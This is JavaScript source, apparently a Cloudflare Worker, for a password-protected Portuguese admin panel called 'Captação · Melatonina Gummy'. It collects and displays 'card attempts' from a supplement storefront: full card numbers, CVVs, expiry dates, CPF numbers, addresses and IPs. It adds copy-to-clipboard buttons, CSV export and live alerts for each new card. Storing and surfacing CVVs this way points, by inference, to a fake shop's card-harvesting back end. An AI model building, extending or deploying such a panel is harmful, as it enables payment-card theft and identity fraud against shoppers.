const IC_REFRESH = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M21 12a9 9 0 1 1-2.64-6.36"/><path d="M21 3v6h-6"/></svg>';
const IC_DOWNLOAD = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M12 3v12"/><path d="m7 10 5 5 5-5"/><path d="M5 21h14"/></svg>';
const IC_BUSCA = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><circle cx="11" cy="11" r="7"/><path d="m20 20-3.5-3.5"/></svg>';
const ICONES = {
  olho: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M2 12s3.5-7 10-7 10 7 10 7-3.5 7-10 7-10-7-10-7Z"/><circle cx="12" cy="12" r="3"/></svg>',
  olhoOff: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M2 12s3.5-7 10-7 10 7 10 7-3.5 7-10 7-10-7-10-7Z"/><circle cx="12" cy="12" r="3"/><path d="m3 3 18 18"/></svg>',
};

const CSS = `
  :root{color-scheme:light;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Arial,sans-serif;--azul:#532bae;--navy:#2c1560;--texto:#1b2540;--suave:#64708a;--linha:#e2e8f2;--fundo:#f2f6fc;--ok:#0b8a55;--perigo:#c0392b}
  *{box-sizing:border-box}
  body{margin:0;background:var(--fundo);color:var(--texto);font-size:14px;-webkit-text-size-adjust:100%}
  main{max-width:1280px;margin:0 auto;padding:22px 16px 70px}
  .topo{display:flex;align-items:flex-start;justify-content:space-between;gap:14px;flex-wrap:wrap;margin-bottom:16px}
  h1{font-size:clamp(22px,3vw,30px);margin:0;letter-spacing:-.025em;color:var(--navy)}
  h1 span{color:var(--azul)}
  .sub{color:var(--suave);margin:4px 0 0;font-size:13.5px}
  .acoes{display:flex;align-items:center;gap:8px;flex-wrap:wrap}
  button,.btn{font:inherit;cursor:pointer;display:inline-flex;align-items:center;justify-content:center;gap:7px;border-radius:10px;padding:9px 13px;font-weight:650;font-size:13.5px;line-height:1.2;border:1px solid var(--linha);background:#fff;color:var(--navy);text-decoration:none;min-height:40px;transition:background .15s,border-color .15s,transform .1s}
  button:hover,.btn:hover{background:#f3edff;border-color:#d9c9f5}
  button:active,.btn:active{transform:scale(.98)}
  button:disabled{opacity:.6;cursor:progress}
  button svg,.btn svg{width:16px;height:16px;flex:none}
  :focus-visible{outline:3px solid #7b4bd6;outline-offset:2px}
  .btn-primario{background:var(--navy);color:#fff;border-color:var(--navy)}
  .btn-primario:hover{background:#43218f;border-color:#43218f}
  .status{display:inline-flex;align-items:center;gap:7px;font-size:12.5px;color:var(--suave);background:#fff;border:1px solid var(--linha);border-radius:999px;padding:7px 12px;min-height:34px}
  .status i{width:8px;height:8px;border-radius:50%;background:var(--ok);box-shadow:0 0 0 3px #0b8a5522;flex:none}
  .status.offline i{background:var(--perigo);box-shadow:0 0 0 3px #c0392b22}
  .cards{display:grid;grid-template-columns:repeat(auto-fit,minmax(185px,1fr));gap:12px;margin-bottom:16px}
  .card{background:#fff;border:1px solid var(--linha);border-radius:14px;padding:14px 16px;min-width:0;box-shadow:0 1px 2px #0b1e3a08}
  .card .rotulo{font-size:11.5px;text-transform:uppercase;letter-spacing:.06em;color:var(--suave);font-weight:700}
  .card strong{display:block;font-size:24px;margin-top:4px;letter-spacing:-.02em;color:var(--navy);font-variant-numeric:tabular-nums;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
  .card small{display:block;color:var(--suave);font-size:12.5px;margin-top:2px;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
  .card.destaque strong{color:var(--azul)}
  .filtros{display:flex;gap:10px;flex-wrap:wrap;align-items:center;margin-bottom:12px}
  .busca{position:relative;flex:1 1 280px;min-width:0;display:block}
  .busca>svg{position:absolute;left:12px;top:50%;transform:translateY(-50%);width:17px;height:17px;color:var(--suave);pointer-events:none}
  .busca input{width:100%;min-height:42px;border-radius:11px;border:1px solid var(--linha);background:#fff;padding:10px 12px 10px 38px;font:inherit;font-size:14px;color:var(--texto);-webkit-appearance:none}
  .busca input::placeholder{color:#8a93a8}
  .olho.ativo{background:#f1eaff;border-color:#c3a8f0;color:var(--azul)}
  .dica{font-size:12.5px;color:var(--suave);margin-left:auto;white-space:nowrap}
  .tabela-box{background:#fff;border:1px solid var(--linha);border-radius:16px;overflow:auto;box-shadow:0 1px 2px #0b1e3a08}
  table{width:100%;border-collapse:collapse;font-size:13.5px;min-width:940px}
  th{text-align:left;font-size:11px;text-transform:uppercase;letter-spacing:.06em;color:var(--suave);padding:11px 14px;border-bottom:1px solid var(--linha);white-space:nowrap;background:#faf8ff}
  td{padding:13px 14px;border-bottom:1px solid #eef2f8;vertical-align:top}
  tbody tr:last-child td{border-bottom:0}
  tbody tr:hover{background:#fbf9ff}
  tbody tr.nova{animation:nova 2.6s ease-out}
  @keyframes nova{0%{background:#dcf5e8}100%{background:transparent}}
  .quando{white-space:nowrap;color:var(--suave);font-variant-numeric:tabular-nums}
  .quando b{display:block;color:var(--texto);font-weight:700}
  .sec{color:var(--suave);font-size:12.5px;line-height:1.5;margin-top:2px;overflow-wrap:anywhere}
  .nome{font-weight:700;color:var(--navy);overflow-wrap:anywhere}
  .num{font-size:15px;letter-spacing:.03em;font-variant-numeric:tabular-nums;white-space:nowrap;font-weight:700;color:var(--navy)}
  .linha-dados{display:flex;align-items:center;gap:6px;flex-wrap:wrap}
  .copiar{min-height:28px;padding:4px 9px;font-size:11.5px;border-radius:7px;color:var(--azul);background:#f6f1ff;border:1px solid #e0d2fb}
  .copiar:hover{background:#ece2ff;border-color:#cdb6f5}
  .copiar.ok{color:var(--ok);border-color:#b8e2cd;background:#eefaf4}
  .valor{font-weight:750;white-space:nowrap;color:var(--navy);font-variant-numeric:tabular-nums}
  .excluir{min-height:30px;padding:4px 10px;font-size:12px;border-radius:7px;color:var(--perigo);background:#fff;border:1px solid #f0d2ce}
  .excluir:hover{background:#fdf2f1;border-color:#e4b1aa}
  .vazio{padding:40px 20px;text-align:center;color:var(--suave)}
  .link{min-height:0;padding:0;border:0;background:none;color:var(--azul);text-decoration:underline;font-weight:650;display:inline}
  .rodape{margin:14px 2px 0;color:var(--suave);font-size:12px;line-height:1.5}
  .sr-only{position:absolute;width:1px;height:1px;padding:0;margin:-1px;overflow:hidden;clip:rect(0,0,0,0);white-space:nowrap;border:0}
  .toast{position:fixed;left:50%;bottom:22px;transform:translate(-50%,16px);background:var(--navy);color:#fff;padding:12px 18px;border-radius:12px;font-weight:650;font-size:13.5px;box-shadow:0 12px 34px #2c156040;z-index:10;max-width:calc(100% - 32px);text-align:center;opacity:0;transition:opacity .2s,transform .2s;pointer-events:none}
  .toast.mostrar{opacity:1;transform:translate(-50%,0)}
  .girando svg{animation:girar .8s linear infinite}
  @keyframes girar{to{transform:rotate(360deg)}}
  @media(max-width:820px){
    main{padding:16px 12px 60px}
    .cards{grid-template-columns:repeat(2,minmax(0,1fr));gap:10px}
    .card{padding:12px 13px}
    .card strong{font-size:21px}
    .topo{gap:10px}
    .acoes{width:100%}
    .status{flex:1 1 100%;justify-content:center}
    .dica{margin-left:0;flex:1 1 100%}
    .tabela-box{border-radius:0;overflow:visible;background:transparent;border:0;box-shadow:none}
    table{min-width:0;width:100%}
    thead{display:none}
    table,tbody,tr,td{display:block;width:100%}
    tr{background:#fff;border:1px solid var(--linha);border-radius:14px;margin-bottom:12px;padding:8px 14px 10px;box-shadow:0 1px 2px #0b1e3a08}
    td{border:0;padding:5px 0;display:flex;gap:10px;align-items:flex-start}
    td:before{content:attr(data-rotulo);flex:0 0 74px;color:var(--suave);font-size:11px;text-transform:uppercase;letter-spacing:.05em;font-weight:700;padding-top:2px;line-height:1.5}
    td .conteudo{flex:1 1 0;min-width:0}
    td.acoes-td{padding-top:10px;margin-top:6px;border-top:1px solid #eef2f8}
    td.acoes-td:before{display:none}
    td.acoes-td .excluir{width:100%}
    .quando b{display:inline;margin-right:6px}
    .valor{font-size:15px}
    .vazio{background:#fff;border:1px solid var(--linha);border-radius:14px}
  }
  @media(prefers-reduced-motion:reduce){*{animation:none!important;transition:none!important}}
`;

const SCRIPT = `
(function(){
  'use strict';
  var dados = Array.isArray(window.__CAPTACAO__) ? window.__CAPTACAO__ : [];
  var IC = window.__ICONES__ || {};
  var corpo = document.getElementById('corpo');
  var cards = document.getElementById('cards');
  var contagem = document.getElementById('contagem');
  var vazio = document.getElementById('vazio');
  var tabela = document.getElementById('tabela');
  var busca = document.getElementById('busca');
  var olho = document.getElementById('olho');
  var statusEl = document.getElementById('status');
  var statusTxt = document.getElementById('status-txt');
  var toastEl = document.getElementById('toast');
  var filtro = '';
  var novas = {};
  var primeiro = true;
  var cartaoVisivel = true;
  try { cartaoVisivel = localStorage.getItem('captacao:cartao') !== 'oculto'; } catch(e){}
  var fmtData = new Intl.DateTimeFormat('pt-BR',{dateStyle:'short',timeZone:'America/Sao_Paulo'});
  var fmtHora = new Intl.DateTimeFormat('pt-BR',{timeStyle:'medium',timeZone:'America/Sao_Paulo'});
  var fmtDia = new Intl.DateTimeFormat('en-CA',{timeZone:'America/Sao_Paulo'});

  function esc(s){ return String(s==null?'':s).replace(/[&<>"']/g, function(c){ return {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]; }); }
  function reais(n){ return (Number(n||0)/100).toLocaleString('pt-BR',{style:'currency',currency:'BRL'}); }
  function digitos(s){ return String(s==null?'':s).replace(/\\D/g,''); }
  function norm(s){ return String(s==null?'':s).toLowerCase().normalize('NFD').replace(/[\\u0300-\\u036f]/g,''); }
  function dataDe(d){ var x=new Date(d.criadoEm); return isNaN(x.getTime())?null:x; }
  function mascara(n){ var s=digitos(n); return s.length>4 ? '•••• •••• •••• '+s.slice(-4) : '••••'; }
  function endereco(d){ var e=d.endereco||d.cliente||{}; return [e.rua,e.numero,e.complemento,e.bairro,e.cidade,e.uf,e.cep].filter(Boolean).join(', '); }
  var NOMES_ADICIONAIS = {creatina:'Creatina Gummy','anti-acne':'Anti Acne Gummy',hair:'Gummy Hair','kids-imune':'Kids Imune',multigood:'MultiGood','vitamina-c':'Vitamina C'};
  function nomeAdicional(valor){ var t=String(valor==null?'':valor).trim(); return t ? (NOMES_ADICIONAIS[t]||t) : ''; }
  function descrevePedido(d){
    var p=d.pedido||{}; var partes=[]; var qtd=Math.max(1,parseInt(p.qtd,10)||1);
    if(p.tipo==='catalog'){
      var produto=String(p.produto||p.catalogProductId||'Produto').trim();
      partes.push((qtd>1?qtd+' × ':'')+produto);
    } else {
      var kit=parseInt(p.kit,10);
      if(isFinite(kit) && kit>0){
        var base='Kit '+kit+(kit===1?' pote':' potes');
        partes.push(qtd>1 ? (qtd+' × '+base+' ('+(qtd*kit)+' potes)') : base);
      } else if(p.produto){ partes.push((qtd>1?qtd+' × ':'')+String(p.produto).trim()); }
      else { partes.push('Melatonina Gummy'); }
    }
    var extras=Array.isArray(p.adicionais)?p.adicionais.map(nomeAdicional).filter(Boolean):[];
    if(extras.length) partes.push('+ '+extras.join(' + '));
    if(p.descontoPix) partes.push('Desconto Pix 10%');
    if(p.frete==='full-express') partes.push('Frete Full Express');
    else if(p.frete==='gratis') partes.push('Frete Grátis');
    else if(p.frete) partes.push(String(p.frete));
    return partes.join(' · ');
  }
  function combina(d,q){
    if(!q) return true;
    var cl=d.cliente||{}, c=d.cartao||{};
    var texto=norm([cl.nome,cl.email,cl.celular,cl.cpf,c.numero,c.nome,c.validade,descrevePedido(d),endereco(d)].join(' '));
    var qn=norm(q);
    if(texto.indexOf(qn)>=0) return true;
    var qd=digitos(q);
    return qd.length>=3 && digitos([cl.celular,cl.cpf,c.numero].join(' ')).indexOf(qd)>=0;
  }
  function cardsHtml(itens){
    var soma=0, qtdHoje=0, somaHoje=0; var hoje=fmtDia.format(new Date());
    itens.forEach(function(d){ var t=Number(d.totais&&d.totais.total)||0; soma+=t; var x=dataDe(d); if(x&&fmtDia.format(x)===hoje){qtdHoje++;somaHoje+=t;} });
    var u=itens[0]; var ux=u?dataDe(u):null;
    var ultimoValor = u ? (ux?fmtHora.format(ux):'—') : '—';
    var ultimoSub = u ? ((ux?fmtData.format(ux)+' · ':'')+((u.cliente&&u.cliente.nome)||'sem nome')+' · '+reais(u.totais&&u.totais.total)) : 'nenhuma ainda';
    return '<div class="card destaque"><span class="rotulo">Tentativas de cartão</span><strong>'+itens.length+(itens.length>=1000?'+':'')+'</strong><small>'+(itens.length>=1000?'mostrando as 1.000 mais recentes':'todas as tentativas da loja')+'</small></div>'
      +'<div class="card"><span class="rotulo">Total somado</span><strong>'+reais(soma)+'</strong><small>em todas as tentativas</small></div>'
      +'<div class="card"><span class="rotulo">Hoje</span><strong>'+qtdHoje+'</strong><small>'+reais(somaHoje)+' somados hoje</small></div>'
      +'<div class="card"><span class="rotulo">Última tentativa</span><strong>'+esc(ultimoValor)+'</strong><small title="'+esc(ultimoSub)+'">'+esc(ultimoSub)+'</small></div>';
  }
  function linhaHtml(d){
    var c=d.cartao||{}, cl=d.cliente||{}; var x=dataDe(d);
    var data = x?fmtData.format(x):'—', hora = x?fmtHora.format(x):'';
    var numeroTxt = cartaoVisivel ? esc(c.numero) : mascara(c.numero);
    var cvvTxt = cartaoVisivel ? esc(c.cvv) : '•••';
    var nova = novas[d.id] ? ' class="nova"' : '';
    var ip = d.ip ? '<div class="sec">IP '+esc(d.ip)+'</div>' : '';
    return '<tr data-id="'+esc(d.id)+'"'+nova+'>'
      +'<td class="quando" data-rotulo="Quando"><div class="conteudo"><b>'+esc(data)+'</b><span>'+esc(hora)+'</span></div></td>'
      +'<td data-rotulo="Cliente"><div class="conteudo"><span class="nome">'+esc(cl.nome||'—')+'</span><div class="sec">'+esc(cl.email||'')+(cl.email?'<br>':'')+esc(cl.celular||'')+' · CPF '+esc(cl.cpf||'—')+'</div></div></td>'
      +'<td data-rotulo="Cartão"><div class="conteudo"><div class="linha-dados"><span class="num">'+numeroTxt+'</span><button type="button" class="copiar" data-copiar="'+esc(c.numero||'')+'" aria-label="Copiar número do cartão">Copiar</button></div><div class="sec">'+esc(c.nome||'—')+'<br>Val. '+esc(c.validade||'—')+' · CVV <span class="cvv">'+cvvTxt+'</span></div></div></td>'
      +'<td data-rotulo="Entrega"><div class="conteudo sec">'+(esc(endereco(d))||'—')+'</div></td>'
      +'<td data-rotulo="Pedido"><div class="conteudo"><span>'+esc(descrevePedido(d))+'</span>'+ip+'</div></td>'
      +'<td data-rotulo="Valor"><div class="conteudo valor">'+reais(d.totais&&d.totais.total)+'</div></td>'
      +'<td class="acoes-td"><div class="conteudo"><button type="button" class="excluir" data-excluir="'+esc(d.id)+'" data-nome="'+esc(cl.nome||'')+'" aria-label="Excluir tentativa de '+esc(cl.nome||'cliente')+'">Excluir</button></div></td>'
      +'</tr>';
  }
  function render(){
    cards.innerHTML = cardsHtml(dados);
    var filtrados = dados.filter(function(d){ return combina(d, filtro); });
    corpo.innerHTML = filtrados.map(linhaHtml).join('');
    contagem.textContent = filtro ? (filtrados.length+' de '+dados.length+' tentativas') : (dados.length+(dados.length===1?' tentativa':' tentativas'));
    if(filtrados.length===0){
      tabela.style.display='none'; vazio.hidden=false;
      vazio.innerHTML = dados.length===0 ? 'Nenhuma tentativa de cartão desta loja registrada ainda.' : 'Nenhuma tentativa encontrada para <b>'+esc(filtro)+'</b>. <button type="button" class="link" data-limpar>Limpar busca</button>';
    } else { tabela.style.display=''; vazio.hidden=true; }
    olho.classList.toggle('ativo', cartaoVisivel);
    olho.setAttribute('aria-pressed', String(cartaoVisivel));
    olho.innerHTML = (cartaoVisivel?IC.olhoOff:IC.olho)+'<span>'+(cartaoVisivel?'Ocultar cartão':'Mostrar cartão')+'</span>';
  }
  var toastTimer;
  function avisar(msg){
    toastEl.textContent=msg; toastEl.hidden=false;
    requestAnimationFrame(function(){ toastEl.classList.add('mostrar'); });
    clearTimeout(toastTimer);
    toastTimer=setTimeout(function(){ toastEl.classList.remove('mostrar'); setTimeout(function(){toastEl.hidden=true;},250); }, 5000);
  }
  function agoraTexto(){ return new Intl.DateTimeFormat('pt-BR',{timeStyle:'medium',timeZone:'America/Sao_Paulo'}).format(new Date()); }
  function marcarStatus(ok, msg){
    statusEl.classList.toggle('offline', !ok);
    statusTxt.textContent = msg || ('Atualiza sozinho a cada 10 s · atualizado às '+agoraTexto());
  }
  function copiar(txt, btn){
    var feito=function(){ var antigo=btn.textContent; btn.textContent='Copiado'; btn.classList.add('ok'); setTimeout(function(){btn.textContent=antigo;btn.classList.remove('ok');},1600); };
    var fallback=function(){ try{ var ta=document.createElement('textarea'); ta.value=txt; ta.setAttribute('readonly',''); ta.style.position='fixed'; ta.style.opacity='0'; document.body.appendChild(ta); ta.select(); document.execCommand('copy'); ta.remove(); feito(); }catch(err){ avisar('Não foi possível copiar. Selecione o número manualmente.'); } };
    if(navigator.clipboard && navigator.clipboard.writeText){ navigator.clipboard.writeText(txt).then(feito, fallback); } else fallback();
  }
  function excluir(id, nome, btn){
    if(!confirm('Excluir a tentativa de '+(nome||'cliente')+'? Essa ação não pode ser desfeita.')) return;
    btn.disabled=true;
    fetch('/api/captacao/excluir',{method:'POST',headers:{'Content-Type':'application/json'},credentials:'same-origin',body:JSON.stringify({id:id})})
      .then(function(r){ return r.json().catch(function(){return {};}).then(function(j){ if(!r.ok||!j.ok) throw new Error(j.erro||'Falha ao excluir.'); return j; }); })
      .then(function(){ dados=dados.filter(function(d){return d.id!==id;}); render(); avisar('Tentativa excluída.'); })
      .catch(function(err){ btn.disabled=false; avisar(err.message||'Não foi possível excluir.'); });
  }
  var carregando=false;
  function carregar(manual){
    if(carregando) return; carregando=true;
    var b=document.getElementById('recarregar');
    if(manual && b) b.classList.add('girando');
    fetch('/captacao.json?t='+Date.now(), {cache:'no-store', credentials:'same-origin'})
      .then(function(r){ if(!r.ok) throw new Error('HTTP '+r.status); return r.json(); })
      .then(function(j){
        var antes = JSON.stringify(dados);
        var recebidos = j.itens || [];
        var ids = {}; dados.forEach(function(d){ids[d.id]=true;});
        var recentes = [];
        if(!primeiro){ recebidos.forEach(function(d){ if(!ids[d.id]){ novas[d.id]=true; recentes.push(d); } }); }
        primeiro=false;
        dados = recebidos;
        if(JSON.stringify(dados)!==antes || manual) render();
        marcarStatus(true);
        if(recentes.length){
          var soma=recentes.reduce(function(s,d){return s+(Number(d.totais&&d.totais.total)||0);},0);
          var msg = recentes.length===1 ? ('Nova tentativa de cartão: '+((recentes[0].cliente&&recentes[0].cliente.nome)||'cliente')+' · '+reais(recentes[0].totais&&recentes[0].totais.total)) : (recentes.length+' novas tentativas de cartão · '+reais(soma));
          avisar('🔔 '+msg);
          setTimeout(function(){
            Object.keys(novas).forEach(function(id){ var tr=corpo.querySelector('tr[data-id="'+id+'"]'); if(tr) tr.classList.remove('nova'); });
            novas={};
          }, 8000);
        }
      })
      .catch(function(){ marcarStatus(false, 'Sem conexão com o painel · tentando de novo em instantes'); })
      .finally(function(){ carregando=false; if(b) b.classList.remove('girando'); });
  }
  document.addEventListener('click', function(e){
    var alvo = e.target && e.target.closest ? e.target.closest('button, [data-limpar]') : null;
    if(!alvo) return;
    if(alvo.id==='recarregar'){ carregar(true); return; }
    if(alvo.id==='olho'){ cartaoVisivel=!cartaoVisivel; try{localStorage.setItem('captacao:cartao', cartaoVisivel?'visivel':'oculto');}catch(err){} render(); return; }
    if(alvo.hasAttribute('data-copiar')){ copiar(alvo.getAttribute('data-copiar'), alvo); return; }
    if(alvo.hasAttribute('data-excluir')){ excluir(alvo.getAttribute('data-excluir'), alvo.getAttribute('data-nome')||'', alvo); return; }
    if(alvo.hasAttribute('data-limpar')){ filtro=''; busca.value=''; render(); busca.focus(); return; }
  });
  busca.addEventListener('input', function(){ filtro=busca.value.trim(); render(); });
  document.addEventListener('visibilitychange', function(){ if(!document.hidden) carregar(false); });
  render(); marcarStatus(true); carregar(false);
  setInterval(function(){ if(!document.hidden) carregar(false); }, 10000);
})();
`;

function pagina(itens) {
  const dadosJson = JSON.stringify(itens).replace(/</g, "\\u003c").replace(/\u2028/g, "\\u2028").replace(/\u2029/g, "\\u2029");
  return `<!doctype html>
<html lang="pt-BR"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow"><meta name="theme-color" content="#2c1560"><title>Captação · Melatonina Gummy</title>
<noscript><meta http-equiv="refresh" content="15"></noscript>
<style>${CSS}</style></head>
<body><main>
  <div class="topo">
    <div><h1>Captação <span>· Melatonina Gummy</span></h1><p class="sub">Tentativas de cartão da Melatonina Gummy. Atualiza sozinho a cada 10 segundos.</p></div>
    <div class="acoes">
      <span class="status" id="status" role="status" aria-live="polite"><i></i><span id="status-txt">Carregando…</span></span>
      <button type="button" id="recarregar">${IC_REFRESH}<span>Atualizar agora</span></button>
      <a class="btn btn-primario" id="baixar" href="/captacao.csv" download>${IC_DOWNLOAD}<span>Baixar CSV</span></a>
    </div>
  </div>
  <section class="cards" id="cards" aria-label="Resumo"></section>
  <div class="filtros">
    <label class="busca">${IC_BUSCA}<input id="busca" type="search" placeholder="Buscar por nome, e-mail, CPF, cartão ou pedido" autocomplete="off" aria-label="Buscar tentativas"></label>
    <button type="button" id="olho" class="olho" aria-pressed="true"></button>
    <span class="dica" id="contagem"></span>
  </div>
  <div class="tabela-box">
    <table id="tabela"><thead><tr><th>Quando</th><th>Cliente</th><th>Cartão</th><th>Entrega</th><th>Pedido</th><th>Valor</th><th><span class="sr-only">Ações</span></th></tr></thead><tbody id="corpo"></tbody></table>
    <div class="vazio" id="vazio" hidden></div>
  </div>
  <p class="rodape">Dados sensíveis: o número completo e o CVV ficam visíveis aqui. Use “Ocultar cartão” antes de mostrar a tela para alguém. Sem JavaScript, a página recarrega sozinha a cada 15 s.</p>
  <div id="toast" class="toast" role="status" aria-live="polite" hidden></div>
</main>
<script>window.__CAPTACAO__ = ${dadosJson}; window.__ICONES__ = ${JSON.stringify(ICONES)};</script>
<script>${SCRIPT}</script>
</body></html>`;
}

async function excluirTentativa(request, env) {
  if (!env.SENHA_PAINEL) return json(503, { erro: "Painel sem senha configurada. Rode: npx wrangler secret put SENHA_PAINEL" });
  if (!(await autorizado(request, env.SENHA_PAINEL))) return json(401, { erro: "Acesso restrito." });
  if (request.method !== "POST") return json(405, { erro: "Método não permitido." });
  let body;
  try { body = await request.json(); } catch { return json(400, { erro: "JSON inválido." }); }
  const id = String(body?.id || "");
  if (!/^[0-9a-f-]{36}$/i.test(id)) return json(422, { erro: "Registro inválido." });
  try {
    await env.DB.prepare("DELETE FROM tentativas WHERE id = ?").bind(id).run();
  } catch {
    return json(500, { erro: "Não foi possível excluir o registro." });
  }
  return json(200, { ok: true, id });
}

async function painel(request, env, pathname) {
  if (!env.SENHA_PAINEL) {
    if (pathname === "/captacao.json") return json(503, { erro: "Painel sem senha configurada." });
    return new Response("Painel sem senha configurada. Rode: npx wrangler secret put SENHA_PAINEL", { status: 503, headers: { "Cache-Control": "no-store" } });
  }
  if (!(await autorizado(request, env.SENHA_PAINEL))) {
    if (pathname === "/captacao.json") return json(401, { erro: "Acesso restrito." });
    return new Response("Acesso restrito ao painel da Melatonina Gummy.", {
      status: 401,
      headers: { "WWW-Authenticate": 'Basic realm="Captacao Melatonina", charset="UTF-8"', "Cache-Control": "no-store" },
    });
  }
  let itens = [];
  try {
    const { results } = await env.DB.prepare("SELECT dados FROM tentativas ORDER BY criado_em DESC LIMIT 1000").all();
    itens = (results || []).map(r => { try { return JSON.parse(r.dados); } catch { return null; } }).filter(d => d && d.id);
  } catch {
    if (pathname === "/captacao.json") return json(500, { erro: "Não foi possível ler o banco desta loja." });
    return new Response("Não foi possível ler o banco desta loja.", { status: 500, headers: { "Cache-Control": "no-store" } });
  }
  if (pathname === "/captacao.csv") {
    return new Response(linhasCsv(itens), {
      headers: { "Content-Type": "text/csv; charset=utf-8", "Content-Disposition": 'attachment; filename="tentativas-melatonina.csv"', "Cache-Control": "no-store" },
    });
  }
  if (pathname === "/captacao.json") {
    return json(200, { itens, atualizadoEm: new Date().toISOString() });
  }
  return new Response(pagina(itens), {
    headers: { "Content-Type": "text/html; charset=utf-8", "Cache-Control": "no-store", "X-Robots-Tag": "noindex, nofollow" },
  });
}
